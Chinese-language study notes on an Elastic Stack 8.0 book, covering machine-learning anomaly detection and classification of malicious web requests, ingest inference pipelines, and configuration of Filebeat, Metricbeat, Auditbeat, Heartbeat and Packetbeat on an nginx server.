- **首次在 `admin/login.php` 观测到异常数据传输量** —— 数据量**比预期高出 100 倍以上**；流量来自**单一 `source.ip`**，**地理位置在马来西亚**（**该位置不在本应用的正常/预期地理位置范围内**）。
- 同一源 IP **随后**又与 **`user/customer.php`** 和 **`user/order.php`** 交互，数据传输量异常（**比预期高 64 倍**），相对于环境中所有其他源 IP 而言。
- 异常活动在首次活动**之后连续 2 天**又短暂出现，流量模式同样高量。
- **事件率 job 里只出现过一个大尖峰，时间大致对应 `admin/login.php` 的高流量** —— 这意味着后面那些 URL 路径（`user/customer.php`、`user/order.php`）上的高数据量是**通过少量交易达成的**。
- **推断**：一个**未授权用户（来自单一源 IP）很可能获取了应用访问权**（来自最初的事件尖峰），**随后发送请求下载大量数据**。

> [!info] 建议复习原书图表：第 162 页 - 图 5.9 Multi-metric job summary；第 163 页 - 图 5.10 Anomaly Explorer for a multi-metric job；图 5.11 Tabular view of anomalies；第 164 页 - 图 5.12 Charts displaying values for individual metrics
> 核心结论：**"influencer + split field" 让异常从"系统级的一个数字"变成"哪个 URL、哪个 IP、哪个国家"** —— 这才是可行动的告警。
> 图 5.12 需在 Kibana 的 anomaly timeline 热力图上**点击某个单元格**才能看到。

##### 5.5.3 Comparing the behavior of source IP addresses against the population（p165）

问题：第二个 job 显示**很多异常源自单一 IP**。那么**该 IP 的活动相对于数据集中其余源 IP（或源 IP 全体 population）有多异常？** → 用 **population job**。

配置步骤（p165-166）：

1. 用 `webapp` data view 新建一个 **population** anomaly detection job
2. 使用数据的**完整时间范围** → continue
3. **Population field** 用于把相关数据归组 —— 用 **`source.ip`**，这样**来自同一 IP 的所有流量被视为相关**
4. 第一个 metric 选 **`Count(Event Rate)`** —— 检测**产生过多事件（相对于其余 population）**的源 IP
5. 选 **`Mean(http.request.bytes)`** 与 **`Mean(http.response.bytes)`** 以跟踪异常数据传输量 → Next
6. Influencers 选 **`source.geo.country_name`** 与 **`user_agent.name`**，**外加自动加入的 `source.ip`**
7. 提供 job ID，本例用 **`population-source-ip`**
8. Next 看摘要并跑 job
9. 在 **Anomaly Explorer** 页面查看结果

**结论**（p167，原书用特殊项目符号排版，此处整理为列表）：

- 如预期，**有一个单一源 IP 在事件率和数据传输量两方面都显著异常**，相对于其余 population。
- 按 **`user_agent.name`** 查看可见：**大部分异常请求来自 `curl` 和某个版本的 Firefox**。
- **population 中其余所有源 IP 的行为相当均匀**，与 IP **`210.19.10.10`** 形成对比。

**用 Discover 看原始事件**（p167）——过滤出"HTTP 200/201 的成功认证请求"，剔除失败认证的噪声：

```
source.ip: "210.19.10.10" AND (http.response.status_code : "200" OR http.response.status_code:"201")
```

> [!note] 最终定性（p168）
> 可以看到**来自该潜在恶意 IP 的事件成功通过应用认证，并在 3 天时间内持续窃取（exfiltrate）客户数据**。

> [!info] 建议复习原书图表：第 166 页 - 图 5.13 Population job summary；图 5.14 Anomaly Explorer heat map for the population job；第 167 页 - 图 5.15 Anomaly heatmap viewed by user agent；第 168 页 - 图 5.16 Raw events upon discovering the record displaying malicious activity
> 核心结论：**single-metric 发现"有事发生"，multi-metric 定位"在哪、是谁"，population 量化"有多异常"** —— 三个 job 构成了完整的调查链，最后用 Discover 的 KQL 落锤定性。

#### 5.6 Running classification on data（p168）

**无监督异常检测**的价值：发现**异常/意外行为**以引导调查与分析，能挖出**静默故障、意外使用模式、资源滥用或恶意用户活动**。但这只是 ML 支持的一类用例。

**有监督的典型前提**：常有历史数据，**事后分析很容易给这些数据打上有意义的标签**。两例：

1. 有订阅制在线应用的**服务使用数据 + 取消订阅记录** → 可以给使用活动快照打上"**该客户是否流失**"的标签。
2. IT 团队有 web 应用日志，**事后分析**发现某些请求的 payload 与正常请求不同 → 可以给"**密码喷洒（password spraying）尝试**"这类恶意事件打标签。

**用"输入数据 + 带标签的结果"训练模型的价值**（p169）：可采取**主动且及时的数据驱动行动** —— 可能流失的用户可被提供折扣或教程；**发起恶意请求的 IP 可被主动封禁**（无需人工干预），安全团队可被告警以采取更广泛的行动（**强制双因素认证、要求用户改密码**）。

**Data Frame Analytics 的两个主要功能**（p169）：

| 功能 | 用途 | 例子 |
|---|---|---|
| **Regression（回归）** | **预测字段的标量值** | 给定航线/日期的**预估机票价格**；某用户对某部电影的**喜爱程度** |
| **Classification（分类）** | **预测给定事件属于哪个类别** | payload 是否表示**恶意构造的请求**；借款人**是否会按时还款** |

##### 5.6.1 Predicting maliciously crafted requests using classification（p169）

思路：实现一个 **classification job**，分析 web 应用请求中的特征以**预测请求是否恶意**。依据请求的性质以及前面异常检测 job 的一些发现，**恶意请求的 request/response 大小与标准的用户生成请求不同**。

**先灌入带标签的数据集**（CSV 里多了一列 Boolean 的 `malicious`）：

```bash
# 1. 改好 webapp-tagged-logstash.conf 里的凭据，用 Logstash 灌入
logstash-8.0.0/bin/logstash -f webapp-tagged-logstash.conf < webapp-tagged.csv

# 2. 确认数据
GET webapp-tagged/_search

# 3. 为 webapp-tagged 索引建 data view（时间字段 @timestamp）
```

**配置 classification job**（p170）：

1. Kibana **machine learning app** → **Data Frame Analytics** 标签页 → 新建 job
2. 选 **`webapp-tagged`** data view
3. Job 配置选 **Classification**
4. **dependent variable（因变量）** = 含用于分类的标签的字段 → 选 **`malicious`**
5. 在下表中选择要 **included fields**（参与训练的特征）：
   - **A. `event.action`**
   - **B. `http.request.bytes`**
   - **C. `http.request.method`**
   - **D. `http.response.bytes`**
   - **E. `http.response.status_code`**
   - **F. `url.path`**
6. **Training percent** 表示**多少比例的数据集用于训练模型** → 滑块调到 **90%** → Continue
7. 本例不调整额外选项 → Continue
8. 提供 job ID，本例用 **`classification-request-payloads`**
9. **Create** 开始 job 并监控进度（几秒钟）→ 就绪后点 **View results**

**结果解读**（p171-172）：

- **Analysis pane** 显示 job 配置摘要与进度。
- **Model evaluation pane** 显示 **confusion matrix（混淆矩阵）**：

| 术语 | 含义 | 矩阵表示 |
|---|---|---|
| **TN（True negatives）** | 非恶意事件被模型**正确**分类为非恶意 | `(false, false)` |
| **TP（True positives）** | 恶意事件被模型**正确**分类为恶意 | `(true, true)` |
| **FP（False positives）** | 非恶意事件被模型**错误**分类为恶意 | `(false, true)` |
| **FN（False negatives）** | 恶意事件被模型**错误**分类为非恶意 | `(true, false)` |

- **本例结果**：模型**把所有恶意事件都分类为恶意、把所有非恶意事件都分类为非恶意**（完美分类）。
- **Results pane** 提供带 **prediction** 与 **probability score** 的文档级细粒度明细。到 **Data Frame Analytics 页面 → Models** 可看到训练好的模型。

> [!warning] 易错点：混淆矩阵的表示顺序
> 原书用的是 **`(actual, predicted)`** 顺序：FP 被写成 `(false, true)` = **实际 false（非恶意）但预测 true（恶意）**。
> 别和常见的 `(predicted, actual)` 记法搞混。

> [!info] 建议复习原书图表：第 171 页 - 图 5.17 Job analysis pane；图 5.18 Confusion matrix for the job；第 172 页 - 图 5.19 Model details
> 核心结论：**classification 的关键输出不是"准不准"这一个数字，而是混淆矩阵 + 每个文档的 prediction probability**——后者才是接进告警/自动化动作时真正要用的字段。

#### 5.7 Inferring against incoming data using machine learning（p172）

**衔接第 4 章**：ingest pipeline 可在索引前转换、处理、富化 incoming 文档；**ingest pipeline 提供 `inference` processor**，可把新文档**跑过训练好的 ML 模型以推断分类或回归结果**。

**步骤 1 —— 创建带 inference processor 的 pipeline**（p173）：

```json
PUT _ingest/pipeline/ml-malicious-request
{
  "processors": [
    {
      "inference": {
        "model_id": "classification-request-payloads-1615680927179",
        "inference_config": {
          "classification": {
            "num_top_classes": 2,
            "results_field": "prediction",
            "top_classes_results_field": "probabilities"
          }
        }
      }
    }
  ]
}
```

> [!note] `model_id` **在不同 Kibana 实例间不同**，可从 **Data Frame Analytics 标签页的 model pane** 获取；本例为 `classification-request-payloads-1615680927179`。
> `inference_config` 用于配置 inference processor 的行为；详细设置：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/inference-processor.html`
>
> **原文笔误（p173）**：原书写 "model_id will **defer** across Kibana instances" —— 语义上应为 **differ**（不同）。

**步骤 2 —— 用样本文档测试**（p173-174）。样本在 `Chapter5/ingest-pipelines` 的 `docs-malicious.json` 与 `docs-not-malicious.json`；预置的 simulate 请求在 `simulate-malicious-docs.json` 与 `simulate-not-malicious-docs.json`：

```json
POST _ingest/pipeline/ml-malicious-request/_simulate
{
  "docs": [
    {
      "_source": {
        "user.name": "u110191",
        "source": {
          "geo": { "country_name": "United States" },
          "ip": "64.213.79.243"
        },
        "url": { "full": "https://host-systems.net/user/manage.php" },
        "http.request.bytes": "132",
        "event.action": "view",
        "@timestamp": "2021-03-15T10:20:00.000Z",
        "http.request.method": "POST",
        "http.response.bytes": "1417",
        "event.kind": "request",
        "http.response.status_code": "200",
        "event.dataset": "weblogs"
      }
    }
  ]
}
```

> [!note] 输出结构（p175）
> API 返回的 **`ml` 对象**包含推断结果：**预测的标签、prediction score（置信度）、以及每个类别的概率**。
> 本例中，由于 **request/response payload 大小与正常运行时相近**，模型**正确地将该事件分类为非恶意**。

**步骤 3 —— 把 inference processor 加进真正处理入库数据的 pipeline**（p176）：

```json
PUT _ingest/pipeline/webapp-pipeline
{
  "processors": [
    { "dissect": { ... } },
    { "remove":  { ... } },
    {
      "inference": {
        "model_id": "classification-request-payloads-1615680927179",
        "inference_config": {
          "classification": {
            "num_top_classes": 2,
            "results_field": "prediction",
            "top_classes_results_field": "probabilities"
          }
        }
      }
    }
  ]
}
```

**步骤 4 —— 灌入新的恶意与正常数据**：

```bash
logstash-8.0.0/bin/logstash -f webapp-logstash.conf < webapp-new-data.csv
logstash-8.0.0/bin/logstash -f webapp-logstash.conf < webapp-password-spraying-attemps.csv
```

> [!warning] 原文笔误（p177）
> 文件名 `webapp-password-spraying-**attemps**.csv` —— 应为 **attempts**。语料中即为此拼写。

**步骤 5 —— 确认数据含推断结果**：

```json
GET webapp/_search?size=1000
{
  "query": {
    "exists": {
      "field": "ml"
    }
  }
}
```

> [!note] 最终闭环（p178）
> 可以在 **Discover** 里探查带推断的数据集。事件显示**密码喷洒尝试被 ML 模型正确标注为恶意**。
> 据此，管理员或分析师**可以设置告警或自动动作**（用 **Kibana alerting 或 Watcher**）来响应未来的潜在系统滥用。Kibana 告警详见第 8 章。

> [!info] 建议复习原书图表：第 175 页 - 图 5.20 Ingest pipeline results containing inference data；第 177 页 - 图 5.21 Indexed documents containing inference results；第 178 页 - 图 5.22 Password spraying attempts with a predicted label
> 核心结论：**"训练（Data Frame Analytics）→ 模型 → inference processor → ingest pipeline → 写入时打标 → Discover/告警"** 是 ES 上把 ML 真正用起来的完整闭环；**推断发生在写入时，不在查询时**，所以不增加查询成本。

#### 5.8 Summary（p178）

> [!question] 第 5 章自测
> 1. 启用 ML 需要什么节点角色？`node.roles` 怎么配？
> 2. 为什么规则告警抓不住"5000 端点中一小部分间歇性失败"这类问题？ML 怎么抓住？
> 3. 无监督 vs 有监督学习的区别？各自的 3 个适用用例？
> 4. ES 把无监督用例实现为哪两个特性？有监督由哪个标签页提供、含哪两类能力？
> 5. 为 ML 准备数据的两条原则？Data Visualizer 的 4 步操作？
> 6. bucket span 大/小分别有什么影响？本例单指标 job 与多指标 job 分别用多大？
> 7. Single Metric Viewer 图表的 4 个构成元素？
> 8. 单指标 job 的三个结论（尖峰时间、倍数、低计数异常的含义）？
> 9. 多指标 job 用的两个 metric 函数、split field、3 个 influencer 分别是什么？
> 10. 为什么用 `Mean` 而不是 `Sum`？什么时候该用 `Sum`？
> 11. 多指标 job 还原出的攻击链是什么（哪个 URL 先、倍数、哪国、后续 URL）？
> 12. population job 的 population field 与 influencers？得出的 3 条结论？
> 13. classification job 的 dependent variable 是什么？6 个 included fields？training percent？
> 14. 混淆矩阵 TN/TP/FP/FN 的定义与 `(actual, predicted)` 表示？
> 15. inference processor 的 `model_id`、`results_field`、`top_classes_results_field` 分别是什么？本例 model_id 是什么？
> 16. 怎么验证推断结果已写入（用什么查询）？

---

### 第 6 章 Collecting and Shipping Data with Beats（p181）

> [!abstract] 本章主线
> 数据可以在环境中**任何地方**产生、来自**大量不同的源系统**，因此**采集并运输（collect and ship）**这些数据到数据平台是关键挑战。
> 用哪个 agent 取决于**事件的性质**（是 log 还是 metric）以及**如何提取它**（**REST API / tail 文件 / 埋点应用**）。本章还演示 **Beats modules 如何保持数据的 schema 与格式一致**，以便下游用例（**搜索、告警、ML 分析**）使用。

> [!tip] 本章覆盖（p181-182）
> - How a Beats agent works and the different agents on offer
> - Collecting logs using **Filebeat**
> - Collecting system or platform metrics using **Metricbeat**
> - Collecting system audit and security events using **Auditbeat**
> - Monitoring the uptime and availability of services using **Heartbeat**
> - Collecting network traffic data using **Packetbeat**

#### 6.1 Technical requirements（p182）

本章用一个 **web server**（服务一个静态 HTML 页面）来演示数据采集。先搭好它：

```bash
# 1. 准备一台虚拟机（本地或云上），至少 2 vCPU + 4 GB 内存。本书用 Ubuntu 16.04

# 2. 安装 nginx
sudo apt-get update
sudo apt-get install nginx

# 3. 确认安装
nginx -v

# 4. 部署本章的静态站点（代码在 Chapter6/html-webpage）
sudo mkdir -p /var/www/elastic-stack-server
cd /tmp
git clone https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0.git
sudo cp -r Getting-Started-with-Elastic-Stack-8.0/Chapter6/html-webpage/* /var/www/elastic-stack-server

# 5. 编辑 /etc/nginx/sites-enabled/default 使用示例页面
#    （参考文件：Chapter6/nginx-configuration.conf）

# 6. 启动 nginx
sudo systemctl restart nginx
sudo systemctl status nginx

# 7. 确认 nginx 访问/错误日志写入 /var/log/nginx
ls -lah /var/log/nginx
```

> [!info] 建议复习原书图表：第 183 页 - 图 6.1 Nginx service running and active；图 6.2 Recipe Search Service web page on the web server；第 184 页 - 图 6.3 Log files generated by the web server
> 核心结论：本章所有 Beat 都跑在**同一台"跑 nginx 的 web 服务器"**上 —— 这正好演示了"**一台主机上按数据类型叠加多个 Beat**"的典型部署形态。

#### 6.2 Introduction to Beats agents（p184）

**现代 IT 环境的关键特征**：有用数据**到处都在产生** —— 网络边缘设备有重要指标；前端/后端/数据库服务器集群会产生关键的 error/warning 日志；客户运行的应用会产生深入的应用性能埋点与 tracing。数据**不仅在环境中分散，其信息性质、结构方式和采集方式也各不相同**。

数据产生后，通常需要被**送到集中式日志平台**以进行搜索、关联与分析。**Beats agent 就是为采集并把数据运送到这样的集中目的地而设计的**。

> [!note] log vs metric 的定义（p184 Note）
> - **log**：关于**系统或应用产生的某个特定事件**的信息
> - **metric**：**在给定时间点**对系统或应用**状态的测量**

**官方 Beats 清单与采集能力**（p185，比第 1 章更详细）：

| Beat | 采集能力 |
|---|---|
| **Filebeat** | 从多种位置采集系统与应用的**日志数据**：**A. 磁盘上的文件**、**B. HTTP API 端点**、**C. Kafka / Azure Event Hubs / GCP Pub/Sub 等消息流**、**D. Syslog 监听器** |
| **Metricbeat** | 从一系列受支持的系统与协议采集**系统、应用与平台指标** |
| **Auditbeat** | 采集由 **Linux Auditing System（即 auditd）**框架规定的**操作系统审计数据** |
| **Heartbeat** | 通过 **ICMP、TCP、HTTP** 协议探测，采集信息并监控**应用与服务的 uptime 与可用性** |
| **Packetbeat** | 在给定主机上采集并解码**实时网络包信息**。**所有通信的 network flow 信息都会被捕获**，**选定协议还可进一步解码**以深入了解系统上的活动 |
| **Winlogbeat** | 从 Windows API 采集 **Windows 事件日志**（system、application、security 等） |
| **Functionbeat** | 特殊 Beat，可作为函数运行在 **AWS Lambda 或 Google Cloud Functions** 等无服务器平台上，从 **CloudWatch Logs、GCP Pub/Sub、AWS Kinesis** 等云原生日志源采集数据。**在需要即时扩缩容的云架构模式下尤其有价值** |

#### 6.3 Collecting logs using Filebeat（p185）

nginx 服务 Recipe Search Service 页面时，每个请求都会产生 access 与 error 日志 —— 这些日志常含有关于**web 服务器如何被使用、请求分布、请求来源**的有用洞察。

**配置步骤**（p186）：

**1. 安装 Filebeat**（安装方式见第 2 章）。

**2. 编辑配置文件** —— Linux 包安装在 **`/etc/filebeat/filebeat.yml`**；tar 包在 **`config/`** 目录。参考文件 `Chapter6/filebeat/filebeat.yml`。

**Filebeat 用 modules 组织不同 input 的配置**。本例用开箱即用的 **nginx module**，它从 **`/etc/filebeat` 下的 `modules.d/` 目录**加载（Filebeat 称之为 `path.config`）：

```yaml
filebeat.config.modules:
  # Glob pattern for configuration loading
  path: ${path.config}/modules.d/*.yml
```

Filebeat 模块清单：`https://www.elastic.co/guide/en/beats/filebeat/8.0/filebeat-modules-overview.html`

**配置 output 到 ES**：

```yaml
output.elasticsearch:
  # Array of hosts to connect to.
  hosts: ["localhost:9200"]
  # Protocol - either `http` (default) or `https`.
  #protocol: "https"
  username: "elastic"
  password: "changeme"
```

> [!warning] TLS 相关的两个坑（p186）
> 1. 若 Filebeat 与 ES 之间需要 TLS → 在 `output.elasticsearch` 块里把 `protocol` 设为 **`https`**。
> 2. 若目标 ES 集群**使用的 TLS 证书不是由受信任的根 CA 签发** → **还需额外配置 SSL 设置**来定义证书参数。
>    SSL 设置参考：`https://www.elastic.co/guide/en/beats/filebeat/8.0/configuration-ssl.html`

**用 processors 富化元数据**（p187）—— 由于 Beat 常分布在大型复杂环境中，**给事件加上 agent 所在 host / Docker 容器 / K8s 集群 / 云厂商的元数据**很有用：

```yaml
processors:
  - add_host_metadata: ~
  - add_cloud_metadata: ~
```

**启用 nginx module**：

```bash
filebeat modules enable nginx
ls -lah /etc/filebeat/modules.d/nginx.yml
```

> [!note] `modules enable` 到底做了什么（p187，机制考点）
> 按配置，**所有以 `.yml` 结尾的模块文件都会被加载**；而**模块文件默认以 `.disabled` 后缀结尾**。
> **`filebeat modules enable nginx` 这个命令只是简单地把文件重命名以激活模块**（去掉 `.disabled` 后缀）。

**3. 加载 nginx module 所需的 artifacts 到 ES 与 Kibana**（p187）—— **每个 ES 部署只需做一次（或每当激活一个新模块时做一次）**：

```bash
filebeat setup -E "setup.kibana.host=localhost:5601" --modules nginx --dashboards --pipelines
```

Filebeat 会依据 `filebeat.yml` 的配置与已激活模块，加载以下 artifacts：

| # | artifact | 说明 |
|---|---|---|
| **A** | **index template** | 含 Filebeat 索引的 mapping 与 settings |
| **B** | **ILM policy** | 用于 Filebeat 索引，便于管理数据生命周期与留存需求 |
| **C** | **bootstrap index** | 为 Filebeat index pattern 创建（呼应第 4 章 ILM 的 bootstrap index 概念） |
| **D** | **ES ingest pipelines**（模块相关） | **把日志解析成 ECS** |
| **E** | **dashboards、ML jobs、alert 配置**（模块相关，若有） | 加载到 Kibana |

**4. 启动 Filebeat**：

```bash
systemctl start filebeat
```

**5.** 在 **Kibana Discover** 里确认日志可见（可以**访问 web 页面产生流量与日志事件**来验证摄入链路）。

> [!info] 建议复习原书图表：第 188 页 - 图 6.4 Filebeat artifacts set up successfully；第 189 页 - 图 6.5 Nginx logs visible on Kibana
> 核心结论：**`filebeat setup` 一次性把"模板 + ILM + bootstrap index + 解析 pipeline + dashboard"全部装好**——这就是"Beats module 开箱即用"的实质，也是 ECS 落地的主要途径。
> 除 Discover 外，**Kibana 的 Logs app 还能流式展示日志消息**并高亮关键词或日志类型。

> [!note] 更复杂的 Filebeat 用法（自定义应用日志）见第 11 章。

#### 6.4 Using Metricbeat to monitor system and application metrics（p189）

**为什么还要指标**：日志只是可观测性的一面。**metrics 代表组件在任意时间点的内部状态**，是监控与观察 workload 的好办法。
**把 logs 与 metrics 关联起来**，工程师或开发者能快速理解**某组件在做什么**，以及**在给定场景下其内部状态如何随活动而变化** —— 这在**排障**时尤其有用。

**步骤 1-3：让 nginx 暴露内部状态 API**（p189）：

```nginx
server {
    server_name 127.0.0.1;
    location /server-status {
        stub_status;
        allow 127.0.0.1;
        deny all;
    }
}
```

```bash
systemctl restart nginx
```

**步骤 4：安装 Metricbeat，并配置 `/etc/metricbeat/metricbeat.yml`**（p190）：

```yaml
metricbeat.config.modules:
  # Glob pattern for configuration loading
  path: ${path.config}/modules.d/*.yml

output.elasticsearch:
  hosts: ["localhost:9200"]
  #protocol: "https"
  username: "elastic"
  password: "xdZLpBjHu4bFgmEnoh56t7mC"
```

**步骤 5：富化元数据**（p191）：

```yaml
processors:
  - add_host_metadata: ~
  - add_cloud_metadata: ~
```

**启用 nginx module**：

```bash
metricbeat modules enable nginx
```

编辑 `/etc/metricbeat/modules.d/nginx.yml`：

```yaml
- module: nginx
  metricsets:
    - stubstatus
  period: 10s
  # Nginx metrics API
  hosts: ["http://127.0.0.1"]
```

**启用 system module**（OS 指标用于补充 nginx 的可观测性）（p191）：

```bash
metricbeat modules enable system
```

编辑 `/etc/metricbeat/modules.d/system.yml`：

```yaml
- module: system
  period: 10s
  metricsets:
    - cpu
    - load
    - memory
    - network
    ...
- module: system
  period: 1m
  metricsets:
    - filesystem
    - fsstat
- module: system
  period: 15m
  metricsets:
    - uptime
```

> [!note] system module 采集的 5 类指标（p191）
> **A. CPU 使用率与利用率**；**B. 系统内存使用**；**C. 网络 I/O**；**D. 运行中的进程指标**；**E. 文件系统使用（每个磁盘挂载点）**
>
> **采集周期的分层设计值得注意**：`cpu/load/memory/network` 用 **10s**；`filesystem/fsstat` 用 **1m**；`uptime` 用 **15m** —— **按指标变化速度设定采集频率**，是控制数据量与成本的关键手法。

**步骤 7：setup 并启动**：

```bash
metricbeat setup -E "setup.kibana.host=localhost:5601"
systemctl start metricbeat
```

> [!info] 建议复习原书图表：第 192 页 - 图 6.6 Metricbeat artifacts set up successfully；第 193 页 - 图 6.7 Metric events visible on Kibana；图 6.8 Infrastructure view on the Kibana Metrics app；第 194 页 - 图 6.9 [Metricbeat Nginx] Overview dashboard；图 6.10 [Metricbeat System] Overview dashboard
> 核心结论：**`[Metricbeat Nginx] Overview` dashboard 展示活跃连接数、请求数、handle/drop 率；`[Metricbeat System] Overview` dashboard 展示 CPU/内存使用、磁盘使用、运行进程数、系统负载**。
> 这体现了"**指标看趋势、日志看细节**"的分工。

#### 6.5 Monitoring operating system audit data using Auditbeat（p195）

**为什么要审计数据**：监控与 workload 直接相关的日志和指标很有用，但**全面可观测性的一个重要元素是监控承载 workload 的机器上的配置变更**。来自 OS 的审计数据能指示**可能导致 bug 或非预期行为的变更、违反安全策略、或用户进行未授权变更**。

- **Auditbeat 利用 Linux 审计框架（auditd）**一致且可靠地从主机采集审计/安全相关数据。
- **采集范围**：
  1. **Linux 内核事件** —— 与**未授权文件访问**和**远程访问**相关
  2. **关键文件与文件路径上的变更**
  3. **系统上的软件包、进程、套接字与用户活动**
- **auditd 上的数据采集可用 rules 控制**；**精选规则可从公开的加固与最佳实践指南中找到**。

**配置**（p195-197，本例演示**直接在 `auditbeat.yml` 里写配置**，而不是 Filebeat/Metricbeat 那样用 `modules.d/` 加载）：

```yaml
# 检测 64 位主机 OS 上使用 32 位 API 的情况（潜在攻击面）
- module: auditd
  audit_rules: |
    -a always,exit -F arch=b32 -S all -F key=32bit-abi
    -a always,exit -F arch=b64 -S execve,execveat -k exec
    -a always,exit -F arch=b64 -S accept,bind,connect -F key=external-access
```

```yaml
# 监视主机上用户与组身份的任何变更
    -w /etc/group   -p wa -k identity
    -w /etc/passwd  -p wa -k identity
    -w /etc/gshadow -p wa -k identity
```

```yaml
# file_integrity 模块监视关键目录中的文件变更
# 可指示二进制文件与配置文件何时被改动
- module: file_integrity
  paths:
  - /bin
  - /usr/bin
  - /sbin
  - /usr/sbin
  - /etc
```

```yaml
# system 模块采集成功/失败登录、进程、套接字事件与用户/主机信息
- module: system
  datasets:
    - host    # General host information, e.g. uptime, IPs
    - login   # User logins, logouts, and system boots.
    - process # Started and stopped processes
    - socket  # Opened and closed sockets
    - user    # User information
  state.period: 12h
```

```yaml
output.elasticsearch:
  hosts: ["localhost:9200"]
  #protocol: "https"
  username: "elastic"
  password: "changeme"

processors:
  - add_host_metadata: ~
  - add_cloud_metadata: ~
```

```bash
auditbeat setup -E "setup.kibana.host=localhost:5601"
systemctl start auditbeat
```

> [!info] 建议复习原书图表：第 197 页 - 图 6.11 Auditbeat artifacts set up successfully；第 198 页 - 图 6.12 [Auditbeat System] Login dashboard on Kibana
> 核心结论：**`[Auditbeat System] Login` dashboard 展示主机上所有登录尝试事件**；**Kibana 的 Security 应用（Hosts 标签页）也能可视化 Auditbeat 采集的部分数据**，快速概览环境中的主机类型、认证事件、 uncommon processes 等（详见第 12 章）。

#### 6.6 Monitoring the uptime and availability of services using Heartbeat（p198）

**为什么要用 Heartbeat**：运行 web 应用的重要一环是**确保它对用户可用且可访问**；各种活动都可能导致 outage 或服务降级。**日志与指标提供 workload 的深度信息**，但**从用户视角监控服务**对保障服务标准很有用。
Heartbeat 可**持续监控资产以确保它们可达且配置正确**。本章用它监控 **Recipe Search Service 页面**以及**用于监控 web 服务器主机的 ES 集群**。

**配置 `/etc/heartbeat/heartbeat.yml`**（p199）：

```yaml
# Heartbeat 用 "monitors" 的概念对给定资产执行 uptime 检查
heartbeat.config.monitors:
  # Directory + glob pattern to search for configuration files
  path: ${path.config}/monitors.d/*.yml
  # If enabled, heartbeat will periodically check the config.monitors path for changes
  reload.enabled: false
  # How often to check for changes
  reload.period: 5s

output.elasticsearch:
  hosts: ["localhost:9200"]
  #protocol: "https"
  username: "elastic"
  password: "changeme"
```

**地理元数据富化**（p199-200）—— 由于互联网资产可从任意地理位置访问，**从互联网上多个位置跟踪可用性、延迟与性能**很有用（**在使用 CDN 这类按用户位置在全球缓存内容的服务时尤其重要**）：

```yaml
processors:
  - add_observer_metadata:
      geo:
        # Token describing this location
        name: on-premise-datacentre
        # Lat, Lon "
        location: "33.8688, 151.2093"
  - add_host_metadata: ~
  - add_cloud_metadata: ~
```

**配置两个 monitor**（p200）：

`/etc/heartbeat/monitors.d/webserver-http.yml`（监控 Recipe Search Service）：

```yaml
- type: http
  id: webserver-1-http
  name: Webserver 1
  schedule: '@every 5s'
  # Configure URLs to ping
  hosts: ["http://localhost"]
```

`/etc/heartbeat/monitors.d/elasticsearch-http.yml`（监控 ES 集群健康）：

```yaml
- type: http
  id: elasticsearch-http
  name: Dev Elasticsearch deployment
  schedule: '@every 5s'
  # Configure URLs to ping
  hosts: ["http://localhost:9200/_cluster/health"]
  # Authentication Credentials
  username: 'elastic'
  password: 'changeme'
```

> [!note] Heartbeat 默认使用 **HTTP GET** 请求，可按需定制：
> ```yaml
>   # Configure HTTP method to use. Only 'HEAD', 'GET' and 'POST' methods are allowed.
> ```

```yaml
  method: "GET"
```

**配置 Heartbeat 检查 ES 的 HTTP 响应以评估集群健康**（p201）—— **收到 HTTP 200 且 JSON 响应中 `status` 字段值为 `green` 时，Heartbeat 才把 monitor 报为 healthy**：

```yaml
  # Expected response settings
  check.response:
    # Expected status code. If not configured or set to 0 any status code not
    # being 404 is accepted.
    status: 200
    # Parses the body as JSON, then checks against the given condition expression
    json:
    - description: Checks if cluster health status is green
      condition:
        equals:
          status: green
```

```bash
# 4. setup（加载 index templates 与 index patterns 等 artifacts）
heartbeat setup -E "setup.kibana.host=localhost:5601"

# 5. 启动服务
systemctl start heartbeat-elastic
```

> [!note] 关键技巧（p201）
> **Heartbeat 不只检查 HTTP 状态码，还能解析 JSON body 并用条件表达式判断** —— 本例用 `equals: status: green` 把"集群健康"变成 uptime 判定条件。这是对"探活"的高级用法。

> [!info] 建议复习原书图表：第 202 页 - 图 6.13 Uptime app on Kibana showing the availability of the workloads
> 核心结论：**Uptime app 不仅能可视化，还能在资产不可用时设置告警或探查细节** —— 与第 4 章 Watcher 形成"外部探活 vs 内部数据告警"的互补。

#### 6.7 Collecting network traffic data using Packetbeat（p202）

**为什么最后一块是网络数据**：前面已覆盖 **workload 本身、主机、配置、对最终用户的可用性**；最后一块拼图是**用 Packetbeat 采集、解码并分析主机网络数据**。

**网络包包含的信息**（p202）：

1. **被服务的网络流量的来源与类型**
2. **使用的协议（及版本）细节及其整体分布**
3. **网络延迟、请求与响应大小的数据**，以及**关于流量内容的一些元数据** —— 例如 **SSL 流量可指示所用的 TLS 版本、关于证书颁发机构与到期日的元数据**等

**额外价值**（p203）：包数据**在检测安全威胁/利用尝试、取证调查、以及排查基础设施中的性能与连接问题时也相当有用**。

**配置 `/etc/packetbeat/packetbeat.yml`**（p203-204）：

```yaml
# 指定要监控的网络接口；可用标签（如 eth0），也可用 any 监控所有可用接口
packetbeat.interfaces.device: any

# 网络流信息采集
packetbeat.flows:
  # Set network flow timeout. Flow is killed if no packet is received before being
  # timed out.
  timeout: 30s
  # Configure reporting period. If set to -1, only killed flows will be reported
  period: 10s
```

```yaml
# 要采集与解码的协议和端口（本例：ICMP、DHCP、DNS、HTTP）
# 支持的协议清单：https://www.elastic.co/guide/en/beats/packetbeat/8.0/configuration-protocols.html
packetbeat.protocols:
- type: icmp
  enabled: true
- type: dhcpv4
  ports: [67, 68]
- type: dns
  ports: [53]
- type: http
  ports: [80]
```

```yaml
output.elasticsearch:
  hosts: ["localhost:9200"]
  #protocol: "https"
  username: "elastic"
  password: "changeme"

processors:
  - add_cloud_metadata: ~
  # HTTP 事件基于 request/response body 中的信息富化 MIME type
  - detect_mime_type:
      field: http.request.body.content
      target: http.request.mime_type
  - detect_mime_type:
      field: http.response.body.content
      target: http.response.mime_type
```

```bash
packetbeat setup -E "setup.kibana.host=localhost:5601"
systemctl start packetbeat
```

> [!note] flow 的两个时间参数（p203）
> - **`timeout: 30s`** —— 网络流超时；**若在超时前没收到包，该 flow 被终止**
> - **`period: 10s`** —— 上报周期；**设为 `-1` 则只上报被终止的 flow**

> [!info] 建议复习原书图表：第 205 页 - 图 6.14 Packetbeat overview dashboard on Kibana
> 核心结论：**`[Packetbeat] Overview` dashboard 提供不同协议的网络流的高层分解**；**Security app 的 Network 标签页还能在安全分析语境下可视化 Packetbeat 网络流**（详见第 12 章）。

